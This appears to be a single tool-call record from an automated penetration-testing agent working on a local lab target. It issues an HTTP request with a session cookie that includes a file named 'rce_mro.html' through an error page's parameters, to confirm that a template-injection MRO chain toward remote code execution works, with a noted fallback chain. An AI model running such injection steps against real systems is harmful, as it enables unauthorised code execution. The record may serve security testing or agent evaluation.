# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含子类列表则确认MRO可用；若500则改用get_flashed_messages链或结束当前子任务","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"class","method":"GET","query-params":"error_type=images/rce_mro.html\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"identifier":"trigger_mro_include","next_movements":[{"id":"try_get_flashed_or_mro","op":"doing"}]}
```

